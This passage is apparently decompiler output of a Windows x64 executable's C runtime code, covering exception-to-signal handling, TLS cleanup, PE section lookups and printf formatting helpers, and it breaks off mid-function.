// WARNING: Removing unreachable block (ram,0x000140001b40)
// WARNING: Removing unreachable block (ram,0x000140001b49)
// WARNING: Removing unreachable block (ram,0x000140001da2)
// WARNING: Removing unreachable block (ram,0x000140001b52)
// WARNING: Removing unreachable block (ram,0x000140001d30)
// WARNING: Removing unreachable block (ram,0x000140001d3e)
// WARNING: Removing unreachable block (ram,0x000140001b64)
// WARNING: Removing unreachable block (ram,0x000140001b75)
// WARNING: Removing unreachable block (ram,0x000140001b7e)
// WARNING: Removing unreachable block (ram,0x000140001b87)
// WARNING: Removing unreachable block (ram,0x000140001c20)
// WARNING: Removing unreachable block (ram,0x000140001d58)
// WARNING: Removing unreachable block (ram,0x000140001d66)
// WARNING: Removing unreachable block (ram,0x000140001c32)
// WARNING: Removing unreachable block (ram,0x000140001c43)
// WARNING: Removing unreachable block (ram,0x000140001c4c)
// WARNING: Removing unreachable block (ram,0x000140001c52)
// WARNING: Removing unreachable block (ram,0x000140001c6a)
// WARNING: Removing unreachable block (ram,0x000140001cc8)
// WARNING: Removing unreachable block (ram,0x000140001d48)
// WARNING: Removing unreachable block (ram,0x000140001d52)
// WARNING: Removing unreachable block (ram,0x000140001cd4)
// WARNING: Removing unreachable block (ram,0x000140001ceb)
// WARNING: Removing unreachable block (ram,0x000140001cf4)
// WARNING: Removing unreachable block (ram,0x000140001be3)
// WARNING: Removing unreachable block (ram,0x000140001d07)
// WARNING: Removing unreachable block (ram,0x000140001b92)
// WARNING: Removing unreachable block (ram,0x000140001d70)
// WARNING: Removing unreachable block (ram,0x000140001d79)
// WARNING: Removing unreachable block (ram,0x000140001d80)
// WARNING: Removing unreachable block (ram,0x000140001d9d)
// WARNING: Removing unreachable block (ram,0x000140001c70)
// WARNING: Removing unreachable block (ram,0x000140001c7e)
// WARNING: Removing unreachable block (ram,0x000140001c90)
// WARNING: Removing unreachable block (ram,0x000140001ca2)
// WARNING: Removing unreachable block (ram,0x000140001caf)
// WARNING: Removing unreachable block (ram,0x000140001cc0)

void FUN_140001a60(undefined8 param_1,undefined8 param_2,ulonglong param_3,ulonglong param_4)

{
  ulonglong uVar1;
  undefined1 auStack_58 [24];
  
  if (DAT_14000c0a0 == 0) {
    DAT_14000c0a0 = 1;
    FUN_140002420();
    uVar1 = FUN_140002670();
    DAT_14000c0a4 = 0;
    DAT_14000c0a8 = auStack_58 + -uVar1;
  }
  return;
}



void FUN_140001e00(undefined8 param_1)

{
  DAT_14000c0b0 = param_1;
  __setusermatherr();
  return;
}



undefined8 FUN_140001e10(undefined8 *param_1)

{
  uint uVar1;
  code *extraout_RAX;
  code *pcVar2;
  undefined8 uVar3;
  code *extraout_RAX_00;
  code *extraout_RAX_01;
  code *extraout_RAX_02;
  
  uVar1 = *(uint *)*param_1;
  if (((uVar1 & 0x20ffffff) == 0x20474343) && ((((uint *)*param_1)[1] & 1) == 0)) {
    return 0xffffffff;
  }
  if (0xc0000096 < uVar1) goto LAB_140001e87;
  if (uVar1 < 0xc000008c) {
    if (uVar1 == 0xc0000005) {
      signal(0xb);
      if (extraout_RAX_02 == (code *)0x1) {
        signal(0xb);
        return 0xffffffff;
      }
      if (extraout_RAX_02 != (code *)0x0) {
        (*extraout_RAX_02)(0xb);
        return 0xffffffff;
      }
      goto LAB_140001e87;
    }
    if (uVar1 < 0xc0000006) {
      if (uVar1 == 0x80000002) {
        return 0xffffffff;
      }
      goto LAB_140001e87;
    }
    if (uVar1 == 0xc0000008) {
      return 0xffffffff;
    }
    if (uVar1 != 0xc000001d) goto LAB_140001e87;
switchD_140001e61_caseD_c0000096:
    signal(4);
    if (extraout_RAX_00 == (code *)0x1) {
      signal(4);
    }
    else {
      if (extraout_RAX_00 == (code *)0x0) goto LAB_140001e87;
      (*extraout_RAX_00)(4);
    }
  }
  else {
    switch(uVar1) {
    case 0xc000008d:
    case 0xc000008e:
    case 0xc000008f:
    case 0xc0000090:
    case 0xc0000091:
    case 0xc0000093:
      signal(8);
      pcVar2 = extraout_RAX;
      if (extraout_RAX == (code *)0x1) {
        signal(8);
        FUN_140001870();
        return 0xffffffff;
      }
      break;
    default:
      goto switchD_140001e61_caseD_c0000092;
    case 0xc0000094:
      signal(8);
      pcVar2 = extraout_RAX_01;
      if (extraout_RAX_01 == (code *)0x1) {
        signal(8);
        return 0xffffffff;
      }
      break;
    case 0xc0000096:
      goto switchD_140001e61_caseD_c0000096;
    }
    if (pcVar2 == (code *)0x0) {
LAB_140001e87:
      if (DAT_14000c0d0 == (code *)0x0) {
        return 0;
      }
                    // WARNING: Could not recover jumptable at 0x000140001e9c. Too many branches
                    // WARNING: Treating indirect jump as call
      uVar3 = (*DAT_14000c0d0)(param_1);
      return uVar3;
    }
    (*pcVar2)(8);
  }
switchD_140001e61_caseD_c0000092:
  return 0xffffffff;
}



void FUN_140001fd0(void)

{
  DWORD *pDVar1;
  DWORD DVar2;
  LPVOID pvVar3;
  
  EnterCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  for (pDVar1 = DAT_14000c0e0; pDVar1 != (DWORD *)0x0; pDVar1 = *(DWORD **)(pDVar1 + 4)) {
    pvVar3 = TlsGetValue(*pDVar1);
    DVar2 = GetLastError();
    if ((pvVar3 != (LPVOID)0x0) && (DVar2 == 0)) {
      (**(code **)(pDVar1 + 2))(pvVar3);
    }
  }
                    // WARNING: Could not recover jumptable at 0x000140002044. Too many branches
                    // WARNING: Treating indirect jump as call
  LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  return;
}



undefined8 FUN_140002050(undefined4 param_1,undefined8 param_2)

{
  undefined4 *puVar1;
  
  if (DAT_14000c0e8 != 0) {
    puVar1 = calloc(1,0x18);
    if (puVar1 == (undefined4 *)0x0) {
      return 0xffffffff;
    }
    *(undefined8 *)(puVar1 + 2) = param_2;
    *puVar1 = param_1;
    EnterCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
    *(undefined4 **)(puVar1 + 4) = DAT_14000c0e0;
    DAT_14000c0e0 = puVar1;
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  }
  return 0;
}



undefined8 FUN_1400020d0(int param_1)

{
  int *piVar1;
  int *_Memory;
  int *piVar2;
  
  if (DAT_14000c0e8 == 0) {
    return 0;
  }
  EnterCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  if (DAT_14000c0e0 != (int *)0x0) {
    piVar1 = DAT_14000c0e0;
    piVar2 = (int *)0x0;
    while (_Memory = piVar1, piVar1 = *(int **)(_Memory + 4), *_Memory != param_1) {
      if (piVar1 == (int *)0x0) goto LAB_140002143;
      piVar2 = _Memory;
    }
    if (piVar2 == (int *)0x0) {
      DAT_14000c0e0 = piVar1;
    }
    else {
      *(int **)(piVar2 + 4) = piVar1;
    }
    free(_Memory);
  }
LAB_140002143:
  LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  return 0;
}



undefined8 FUN_140002170(undefined8 param_1,uint param_2)

{
  void *pvVar1;
  void *_Memory;
  
  if (param_2 == 2) {
    FUN_140001870();
    return 1;
  }
  if (param_2 < 3) {
    if (param_2 == 0) {
      if (DAT_14000c0e8 != 0) {
        FUN_140001fd0();
      }
      if (DAT_14000c0e8 == 1) {
        DAT_14000c0e8 = 1;
        _Memory = DAT_14000c0e0;
        while (_Memory != (void *)0x0) {
          pvVar1 = *(void **)((longlong)_Memory + 0x10);
          free(_Memory);
          _Memory = pvVar1;
        }
        DAT_14000c0e0 = (void *)0x0;
        DAT_14000c0e8 = 0;
        DeleteCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
      }
    }
    else {
      if (DAT_14000c0e8 == 0) {
        InitializeCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
      }
      DAT_14000c0e8 = 1;
    }
  }
  else if ((param_2 == 3) && (DAT_14000c0e8 != 0)) {
    FUN_140001fd0();
  }
  return 1;
}



bool FUN_140002270(short *param_1)

{
  if ((*param_1 == 0x5a4d) &&
     (*(int *)((longlong)param_1 + (longlong)*(int *)(param_1 + 0x1e)) == 0x4550)) {
    return (short)((int *)((longlong)param_1 + (longlong)*(int *)(param_1 + 0x1e)))[6] == 0x20b;
  }
  return false;
}



longlong FUN_1400022a0(longlong param_1,ulonglong param_2)

{
  longlong lVar1;
  longlong lVar2;
  longlong lVar3;
  
  lVar3 = param_1 + *(int *)(param_1 + 0x3c);
  lVar2 = lVar3 + 0x18 + (ulonglong)*(ushort *)(lVar3 + 0x14);
  if (*(ushort *)(lVar3 + 6) != 0) {
    lVar1 = lVar2 + 0x28;
    do {
      if ((*(uint *)(lVar2 + 0xc) <= param_2) &&
         (param_2 < *(uint *)(lVar2 + 0xc) + *(int *)(lVar2 + 8))) {
        return lVar2;
      }
      lVar2 = lVar2 + 0x28;
    } while (lVar2 != lVar1 + (ulonglong)(*(ushort *)(lVar3 + 6) - 1) * 0x28);
  }
  return 0;
}



IMAGE_SECTION_HEADER * FUN_1400022f0(char *param_1)

{
  int iVar1;
  size_t sVar2;
  IMAGE_SECTION_HEADER *_Str1;
  
  sVar2 = strlen(param_1);
  if (sVar2 < 9) {
    _Str1 = &IMAGE_SECTION_HEADER_140000188;
    do {
      iVar1 = strncmp(_Str1->Name,param_1,8);
      if (iVar1 == 0) {
        return _Str1;
      }
      _Str1 = _Str1 + 1;
    } while (_Str1 != (IMAGE_SECTION_HEADER *)&DAT_140000318);
  }
  return (IMAGE_SECTION_HEADER *)0x0;
}



IMAGE_SECTION_HEADER * FUN_1400023a0(longlong param_1)

{
  IMAGE_SECTION_HEADER *pIVar1;
  
  pIVar1 = &IMAGE_SECTION_HEADER_140000188;
  while ((param_1 - 0x140000000U < (ulonglong)(uint)pIVar1->VirtualAddress ||
         ((ulonglong)(pIVar1->VirtualAddress + (pIVar1->Misc).PhysicalAddress) <=
          param_1 - 0x140000000U))) {
    pIVar1 = pIVar1 + 1;
    if (pIVar1 == (IMAGE_SECTION_HEADER *)&DAT_140000318) {
      return (IMAGE_SECTION_HEADER *)0x0;
    }
  }
  return pIVar1;
}



// WARNING: Removing unreachable block (ram,0x00014000243f)

undefined8 FUN_140002420(void)

{
  return 10;
}



// WARNING: Enum "SectionFlags": Some values do not have unique names

IMAGE_SECTION_HEADER * FUN_140002460(longlong param_1)

{
  IMAGE_SECTION_HEADER *pIVar1;
  
  pIVar1 = &IMAGE_SECTION_HEADER_140000188;
  do {
    if ((pIVar1->Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0) {
      if (param_1 == 0) {
        return pIVar1;
      }
      param_1 = param_1 + -1;
    }
    pIVar1 = pIVar1 + 1;
  } while (pIVar1 != (IMAGE_SECTION_HEADER *)&DAT_140000318);
  return (IMAGE_SECTION_HEADER *)0x0;
}



// WARNING: Removing unreachable block (ram,0x0001400024ff)

IMAGE_DOS_HEADER * FUN_1400024e0(void)

{
  return &IMAGE_DOS_HEADER_140000000;
}



// WARNING: Removing unreachable block (ram,0x000140002540)
// WARNING: Enum "SectionFlags": Some values do not have unique names

uint FUN_140002520(longlong param_1)

{
  IMAGE_SECTION_HEADER *pIVar1;
  
  pIVar1 = &IMAGE_SECTION_HEADER_140000188;
  while ((param_1 - 0x140000000U < (ulonglong)(uint)pIVar1->VirtualAddress ||
         ((ulonglong)(pIVar1->VirtualAddress + (pIVar1->Misc).PhysicalAddress) <=
          param_1 - 0x140000000U))) {
    pIVar1 = pIVar1 + 1;
    if (pIVar1 == (IMAGE_SECTION_HEADER *)&DAT_140000318) {
      return 0;
    }
  }
  return ~pIVar1->Characteristics >> 0x1f;
}



// WARNING: Removing unreachable block (ram,0x0001400025d4)

char * FUN_1400025b0(int param_1)

{
  dword *pdVar1;
  IMAGE_SECTION_HEADER *pIVar2;
  
  pIVar2 = &IMAGE_SECTION_HEADER_140000188;
  while ((0xd000 < (uint)pIVar2->VirtualAddress ||
         (pIVar2->VirtualAddress + (pIVar2->Misc).PhysicalAddress < 0xd001))) {
    pIVar2 = pIVar2 + 1;
    if (pIVar2 == (IMAGE_SECTION_HEADER *)&DAT_140000318) {
      return (char *)0x0;
    }
  }
  for (pdVar1 = &DWORD_14000d000; (pdVar1[1] != 0 || (pdVar1[3] != 0)); pdVar1 = pdVar1 + 5) {
    if (param_1 < 1) {
      return IMAGE_DOS_HEADER_140000000.e_magic + pdVar1[3];
    }
    param_1 = param_1 + -1;
  }
  return (char *)0x0;
}



ulonglong FUN_140002670(void)

{
  ulonglong in_RAX;
  ulonglong uVar1;
  undefined8 *puVar2;
  undefined8 local_res8 [4];
  
  puVar2 = local_res8;
  uVar1 = in_RAX;
  if (0xfff < in_RAX) {
    do {
      puVar2 = puVar2 + -0x200;
      *puVar2 = *puVar2;
      uVar1 = uVar1 - 0x1000;
    } while (0x1000 < uVar1);
  }
  *(undefined8 *)((longlong)puVar2 - uVar1) = *(undefined8 *)((longlong)puVar2 - uVar1);
  return in_RAX;
}



int FUN_1400026b0(FILE *param_1,byte *param_2,ulonglong *param_3)

{
  int iVar1;
  
  FUN_140007400(param_1);
  iVar1 = FUN_1400042b0(0x6000,param_1,0,param_2,param_3);
  FUN_140007470(param_1);
  return iVar1;
}



void FUN_140002700(uint param_1,ulonglong *param_2,uint param_3,uint *param_4,uint *param_5)

{
  uint uVar1;
  int iVar2;
  ushort uVar3;
  uint local_24;
  undefined8 local_20;
  ulonglong local_18;
  uint local_10;
  
  local_18 = *param_2;
  local_10 = (uint)param_2[1];
  uVar3 = (ushort)param_2[1] & 0x7fff;
  if ((local_10 & 0x7fff) == 0) {
    if ((int)local_18 == 0 && (int)(local_18 >> 0x20) == 0) {
      local_24 = 0;
      iVar2 = 0;
    }
    else {
      if ((longlong)local_18 < 0) goto LAB_14000273d;
      local_24 = 2;
      iVar2 = -0x403d;
    }
  }
  else if (uVar3 == 0x7fff) {
    if ((local_18 & 0x7fffffff00000000) != 0 || (int)local_18 != 0) {
      local_24 = 4;
      iVar2 = 0;
      uVar1 = 0;
      goto LAB_140002755;
    }
    local_24 = 3;
    iVar2 = 0;
  }
  else {
LAB_14000273d:
    local_24 = 1;
    iVar2 = (int)(short)(uVar3 + 0xbfc2);
  }
  uVar1 = local_10 & 0x8000;
LAB_140002755:
  *param_5 = uVar1;
  FUN_140004f30((int *)&DAT_140008060,iVar2,(uint *)&local_18,&local_24,param_1,param_3,param_4,
                &local_20);
  return;
}



void FUN_1400027f0(int param_1,undefined8 *param_2)

{
  int iVar1;
  
  if (((*(uint *)(param_2 + 1) & 0x4000) != 0) ||
     (iVar1 = *(int *)((longlong)param_2 + 0x24), iVar1 < *(int *)(param_2 + 5))) {
    if ((*(uint *)(param_2 + 1) & 0x2000) != 0) {
      fputc(param_1,(FILE *)*param_2);
      *(int *)((longlong)param_2 + 0x24) = *(int *)((longlong)param_2 + 0x24) + 1;
      return;
    }
    *(char *)((longlong)&((FILE *)*param_2)->_ptr + (longlong)*(int *)((longlong)param_2 + 0x24)) =
         (char)param_1;
    iVar1 = *(int *)((longlong)param_2 + 0x24);
  }
  *(int *)((longlong)param_2 + 0x24) = iVar1 + 1;
  return;
}



void FUN_140002850(longlong param_1,int param_2,undefined8 *param_3)

{
  int iVar1;
  longlong lVar2;
  int iVar3;
  longlong lVar4;
  LPSTR pCVar5;
  LPSTR pCVar6;
  CHAR local_58 [24];
  
  FUN_1400075c0(local_58,L'\0');
  iVar1 = *(int *)(param_3 + 2);
  iVar3 = iVar1;
  if (param_2 <= iVar1) {
    iVar3 = param_2;
  }
  if (-1 < iVar1) {
    param_2 = iVar3;
  }
  if (param_2 < *(int *)((longlong)param_3 + 0xc)) {
    iVar1 = *(int *)((longlong)param_3 + 0xc) - param_2;
    *(int *)((longlong)param_3 + 0xc) = iVar1;
    if ((*(byte *)((longlong)param_3 + 9) & 4) == 0) {
      *(int *)((longlong)param_3 + 0xc) = iVar1 + -1;
      do {
        FUN_1400027f0(0x20,param_3);
        iVar1 = *(int *)((longlong)param_3 + 0xc);
        *(int *)((longlong)param_3 + 0xc) = iVar1 + -1;
      } while (iVar1 != 0);
      if (param_2 < 1) goto LAB_14000296d;
    }
    else if (param_2 < 1) {
      *(int *)((longlong)param_3 + 0xc) = *(int *)((longlong)param_3 + 0xc) + -1;
      goto LAB_140002960;
    }
  }
  else {
    *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
    if (param_2 < 1) {
      *(undefined4 *)((longlong)param_3 + 0xc) = 0xfffffffe;
      return;
    }
  }
  lVar4 = 0;
  do {
    lVar2 = FUN_1400075c0(local_58,*(WCHAR *)(param_1 + lVar4 * 2));
    if ((int)lVar2 < 1) goto LAB_14000296d;
    pCVar5 = local_58;
    do {
      while( true ) {
        pCVar6 = pCVar5 + 1;
        if (((*(uint *)(param_3 + 1) & 0x4000) != 0) ||
           (iVar1 = *(int *)((longlong)param_3 + 0x24), iVar1 < *(int *)(param_3 + 5))) break;
LAB_1400028fa:
        *(int *)((longlong)param_3 + 0x24) = iVar1 + 1;
        pCVar5 = pCVar6;
        if (pCVar6 == local_58 + (ulonglong)((int)lVar2 - 1) + 1) goto LAB_14000293c;
      }
      if ((*(uint *)(param_3 + 1) & 0x2000) == 0) {
        *(CHAR *)((longlong)&((FILE *)*param_3)->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)
                 ) = *pCVar5;
        iVar1 = *(int *)((longlong)param_3 + 0x24);
        goto LAB_1400028fa;
      }
      fputc((int)*pCVar5,(FILE *)*param_3);
      *(int *)((longlong)param_3 + 0x24) = *(int *)((longlong)param_3 + 0x24) + 1;
      pCVar5 = pCVar6;
    } while (pCVar6 != local_58 + (ulonglong)((int)lVar2 - 1) + 1);
LAB_14000293c:
    lVar4 = lVar4 + 1;
  } while (0 < param_2 - (int)lVar4);
  iVar1 = *(int *)((longlong)param_3 + 0xc);
  *(int *)((longlong)param_3 + 0xc) = iVar1 + -1;
  if (iVar1 < 1) {
    return;
  }
LAB_140002960:
  do {
    FUN_1400027f0(0x20,param_3);
LAB_14000296d:
    iVar1 = *(int *)((longlong)param_3 + 0xc);
    *(int *)((longlong)param_3 + 0xc) = iVar1 + -1;
  } while (0 < iVar1);
  return;
}



void FUN_1400029f0(char *param_1,uint param_2,undefined8 *param_3)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  
  uVar1 = *(uint *)(param_3 + 2);
  uVar3 = uVar1;
  if ((int)param_2 <= (int)uVar1) {
    uVar3 = param_2;
  }
  if (-1 < (int)uVar1) {
    param_2 = uVar3;
  }
  if ((int)param_2 < *(int *)((longlong)param_3 + 0xc)) {
    iVar2 = *(int *)((longlong)param_3 + 0xc) - param_2;
    *(int *)((longlong)param_3 + 0xc) = iVar2;
    uVar1 = *(uint *)(param_3 + 1);
    if ((uVar1 & 0x400) == 0) {
      *(int *)((longlong)param_3 + 0xc) = iVar2 + -1;
      do {
        FUN_1400027f0(0x20,param_3);
        iVar2 = *(int *)((longlong)param_3 + 0xc);
        *(int *)((longlong)param_3 + 0xc) = iVar2 + -1;
      } while (iVar2 != 0);
      if (param_2 == 0) goto LAB_140002a91;
      goto LAB_140002a34;
    }
    if (param_2 == 0) {
      *(int *)((longlong)param_3 + 0xc) = *(int *)((longlong)param_3 + 0xc) + -1;
      goto LAB_140002aa1;
    }
  }
  else {
    *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
    if (param_2 == 0) {
      *(undefined4 *)((longlong)param_3 + 0xc) = 0xfffffffe;
      return;
    }
LAB_140002a34:
    uVar1 = *(uint *)(param_3 + 1);
  }
  pcVar4 = param_1;
  while( true ) {
    if (((uVar1 & 0x4000) != 0) ||
       (iVar2 = *(int *)((longlong)param_3 + 0x24), iVar2 < *(int *)(param_3 + 5))) {
      if ((uVar1 & 0x2000) == 0) {
        *(char *)((longlong)&((FILE *)*param_3)->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)
                 ) = *pcVar4;
        iVar2 = *(int *)((longlong)param_3 + 0x24);
      }
      else {
        fputc((int)*pcVar4,(FILE *)*param_3);
        iVar2 = *(int *)((longlong)param_3 + 0x24);
      }
    }
    *(int *)((longlong)param_3 + 0x24) = iVar2 + 1;
    if (pcVar4 + 1 == param_1 + param_2) break;
    uVar1 = *(uint *)(param_3 + 1);
    pcVar4 = pcVar4 + 1;
  }
LAB_140002a91:
  while (iVar2 = *(int *)((longlong)param_3 + 0xc), *(int *)((longlong)param_3 + 0xc) = iVar2 + -1,
        0 < iVar2) {
    uVar1 = *(uint *)(param_3 + 1);
LAB_140002aa1:
    if (((uVar1 & 0x4000) != 0) ||
       (iVar2 = *(int *)((longlong)param_3 + 0x24), iVar2 < *(int *)(param_3 + 5))) {
      if ((uVar1 & 0x2000) == 0) {
        *(undefined1 *)
         ((longlong)&((FILE *)*param_3)->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)) = 0x20
        ;
        iVar2 = *(int *)((longlong)param_3 + 0x24);
      }
      else {
        fputc(0x20,(FILE *)*param_3);
        iVar2 = *(int *)((longlong)param_3 + 0x24);
      }
    }
    *(int *)((longlong)param_3 + 0x24) = iVar2 + 1;
  }
  return;
}



void FUN_140002b40(char *param_1,undefined8 *param_2)

{
  uint uVar1;
  ulonglong uVar2;
  size_t sVar3;
  
  if (param_1 == (char *)0x0) {
    param_1 = "(null)";
  }
  if (*(int *)(param_2 + 2) < 0) {
    sVar3 = strlen(param_1);
    uVar1 = (uint)sVar3;
  }
  else {
    uVar2 = FUN_140007380(param_1,(longlong)*(int *)(param_2 + 2));
    uVar1 = (uint)uVar2;
  }
  FUN_1400029f0(param_1,uVar1,param_2);
  return;
}



void FUN_140002b90(int param_1,longlong param_2,undefined8 *param_3)

{
  uint uVar1;
  byte bVar2;
  longlong lVar3;
  byte *pbVar4;
  byte local_c [4];
  
  uVar1 = *(uint *)(param_3 + 1);
  *(undefined4 *)(param_3 + 2) = 0xffffffff;
  if (param_1 == 0) {
    bVar2 = 0x2b;
    if ((uVar1 & 0x100) == 0) {
      if ((uVar1 & 0x40) == 0) {
        pbVar4 = local_c;
      }
      else {
        pbVar4 = local_c + 1;
        local_c[0] = 0x20;
      }
      goto LAB_140002bcc;
    }
  }
  else {
    bVar2 = 0x2d;
  }
  pbVar4 = local_c + 1;
  local_c[0] = bVar2;
LAB_140002bcc:
  lVar3 = 0;
  do {
    pbVar4[lVar3] = *(byte *)(param_2 + lVar3) & 0xdf | (byte)uVar1 & 0x20;
    lVar3 = lVar3 + 1;
  } while (lVar3 != 3);
  FUN_1400029f0((char *)local_c,((int)pbVar4 + 3) - (int)local_c,param_3);
  return;
}



void FUN_140002c30(int param_1,ulonglong param_2,undefined8 *param_3)

{
  FILE *pFVar1;
  longlong lVar2;
  int iVar3;
  byte bVar4;
  int iVar5;
  int iVar6;
  ulonglong uVar7;
  byte bVar8;
  int iVar9;
  undefined1 *puVar10;
  undefined1 *puVar11;
  byte *pbVar12;
  byte *pbVar13;
  byte *pbVar14;
  uint uVar15;
  byte bVar16;
  byte bVar17;
  byte *pbVar18;
  byte bVar19;
  int iVar20;
  int iVar21;
  bool bVar22;
  undefined1 auStack_78 [32];
  byte abStack_58 [8];
  byte *local_50;
  
  bVar19 = (byte)param_1;
  if (param_1 == 0x6f) {
    iVar20 = *(int *)(param_3 + 2);
    uVar15 = *(uint *)(param_3 + 1);
    if ((uVar15 & 0x1000) != 0) {
      bVar8 = 3;
      goto LAB_140002c79;
    }
    iVar21 = *(int *)((longlong)param_3 + 0xc);
    uVar7 = FUN_140002670();
    bVar8 = 3;
    bVar17 = 7;
    puVar11 = auStack_78 + -uVar7;
    pbVar12 = abStack_58 + -uVar7;
LAB_140002d85:
    puVar10 = puVar11;
    if (param_2 == 0) goto LAB_140002cd8;
LAB_140002d8e:
    local_50 = pbVar12;
    do {
      pbVar13 = pbVar12;
      pbVar14 = pbVar13 + 1;
      bVar4 = bVar17 & (byte)param_2;
      bVar16 = bVar4 + 0x30;
      bVar4 = bVar4 + 0x37 | bVar19 & 0x20;
      if (bVar16 < 0x3a) {
        bVar4 = bVar16;
      }
      param_2 = param_2 >> (bVar8 & 0x3f);
      *pbVar13 = bVar4;
      pbVar18 = local_50;
      pbVar12 = pbVar14;
    } while (param_2 != 0);
    puVar10 = puVar11;
    pbVar12 = local_50;
    if (pbVar14 == local_50) goto LAB_140002cd8;
    iVar5 = (int)pbVar14;
    iVar3 = (int)local_50;
    if (0 < iVar20) {
      iVar9 = iVar5 - iVar3;
      iVar6 = iVar20 - iVar9;
      if (iVar6 < 1) {
        if (param_1 != 0x6f) {
          if (iVar21 <= iVar9) goto LAB_140003090;
          iVar21 = iVar21 - iVar9;
          *(int *)((longlong)param_3 + 0xc) = iVar21;
          goto LAB_140002e0f;
        }
        goto LAB_140003028;
      }
      goto LAB_140002cf1;
    }
    if (param_1 == 0x6f) {
LAB_140003028:
      if ((uVar15 & 0x800) != 0) {
        *pbVar14 = 0x30;
        pbVar12 = pbVar13 + 2;
        goto LAB_140002d0a;
      }
      iVar5 = iVar5 - iVar3;
      if (iVar21 <= iVar5) {
        *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
        pbVar12 = pbVar14;
        goto LAB_140002d35;
      }
      goto LAB_140002fda;
    }
    if (iVar21 <= iVar5 - iVar3) {
LAB_140003090:
      *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
      goto LAB_140003097;
    }
    iVar21 = iVar21 - (iVar5 - iVar3);
    *(int *)((longlong)param_3 + 0xc) = iVar21;
LAB_140002e0f:
    if ((uVar15 & 0x800) == 0) {
      pbVar12 = pbVar14;
      if ((-1 < iVar20) || ((uVar15 & 0x600) != 0x200)) goto LAB_140002e24;
LAB_1400030eb:
      *(undefined8 *)(puVar11 + -8) = 0x1400030fe;
      memset(pbVar14,0x30,(longlong)iVar21);
      pbVar14 = pbVar14 + iVar21;
      if ((uVar15 & 0x800) == 0) goto LAB_14000301d;
      *pbVar14 = bVar19;
      iVar21 = -1;
      pbVar12 = pbVar14 + 2;
      pbVar14[1] = 0x30;
    }
    else {
      iVar21 = iVar21 + -2;
      if (0 < iVar21) {
        if ((iVar20 < 0) && ((uVar15 & 0x600) == 0x200)) goto LAB_1400030eb;
        *pbVar14 = bVar19;
        pbVar12 = pbVar14 + 2;
        pbVar14[1] = 0x30;
LAB_140002e24:
        iVar20 = iVar21 + -1;
        if ((uVar15 & 0x400) == 0) {
          do {
            *(undefined8 *)(puVar11 + -8) = 0x140002e4d;
            FUN_1400027f0(0x20,param_3);
            bVar22 = iVar20 != 0;
            iVar20 = iVar20 + -1;
          } while (bVar22);
          iVar20 = -2;
          iVar21 = -1;
          if (pbVar18 < pbVar12) goto LAB_140002e7d;
          return;
        }
        if (pbVar12 <= pbVar18) goto LAB_140002eda;
        goto LAB_140002e80;
      }
      *pbVar14 = bVar19;
      pbVar12 = pbVar14 + 2;
      pbVar14[1] = 0x30;
    }
  }
  else {
    iVar20 = *(int *)(param_3 + 2);
    uVar15 = *(uint *)(param_3 + 1);
    if ((uVar15 & 0x1000) == 0) {
      iVar21 = *(int *)((longlong)param_3 + 0xc);
      uVar7 = FUN_140002670();
      bVar8 = 4;
      bVar17 = 0xf;
      puVar11 = auStack_78 + -uVar7;
      pbVar12 = abStack_58 + -uVar7;
      goto LAB_140002d85;
    }
    bVar8 = 4;
LAB_140002c79:
    iVar21 = *(int *)((longlong)param_3 + 0xc);
    uVar7 = FUN_140002670();
    lVar2 = -uVar7;
    puVar11 = auStack_78 + lVar2;
    puVar10 = auStack_78 + lVar2;
    pbVar12 = abStack_58 + lVar2;
    bVar17 = (param_1 != 0x6f) * '\b' + 7;
    if (param_2 != 0) goto LAB_140002d8e;
LAB_140002cd8:
    *(uint *)(param_3 + 1) = uVar15 & 0xfffff7ff;
    pbVar18 = pbVar12;
    if (iVar20 < 1) {
LAB_140002fb3:
      pbVar14 = pbVar12;
      if (iVar20 == 0) goto LAB_140002d13;
      pbVar14 = pbVar12 + 1;
      *pbVar12 = 0x30;
      iVar5 = (int)pbVar14 - (int)pbVar18;
      if (iVar21 <= iVar5) goto LAB_140002d24;
LAB_140002fd7:
      uVar15 = *(uint *)(param_3 + 1);
      puVar11 = puVar10;
LAB_140002fda:
      iVar21 = iVar21 - iVar5;
      *(int *)((longlong)param_3 + 0xc) = iVar21;
      if (param_1 != 0x6f) goto LAB_140002e0f;
      pbVar12 = pbVar14;
      if ((-1 < iVar20) || ((uVar15 & 0x600) != 0x200)) goto LAB_140002e24;
      *(undefined8 *)(puVar11 + -8) = 0x140003019;
      memset(pbVar14,0x30,(longlong)iVar21);
      pbVar14 = pbVar14 + iVar21;
LAB_14000301d:
      iVar21 = -1;
      pbVar12 = pbVar14;
    }
    else {
      puVar11 = puVar10;
      pbVar14 = pbVar12;
      iVar6 = iVar20;
LAB_140002cf1:
      pbVar12 = pbVar14 + iVar6;
      *(undefined8 *)(puVar11 + -8) = 0x140002d0a;
      memset(pbVar14,0x30,(longlong)iVar6);
      puVar10 = puVar11;
LAB_140002d0a:
      pbVar14 = pbVar12;
      if (pbVar12 == pbVar18) goto LAB_140002fb3;
LAB_140002d13:
      iVar5 = (int)pbVar14 - (int)pbVar18;
      if (iVar5 < iVar21) goto LAB_140002fd7;
LAB_140002d24:
      *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
      puVar11 = puVar10;
      pbVar12 = pbVar14;
      if (param_1 == 0x6f) {
LAB_140002d35:
        if (pbVar12 <= pbVar18) {
          return;
        }
        uVar15 = *(uint *)(param_3 + 1);
        iVar20 = -2;
        iVar21 = -1;
        goto LAB_140002e80;
      }
      uVar15 = *(uint *)(param_3 + 1);
LAB_140003097:
      iVar21 = -1;
      pbVar12 = pbVar14;
      if ((uVar15 & 0x800) != 0) {
        *pbVar14 = bVar19;
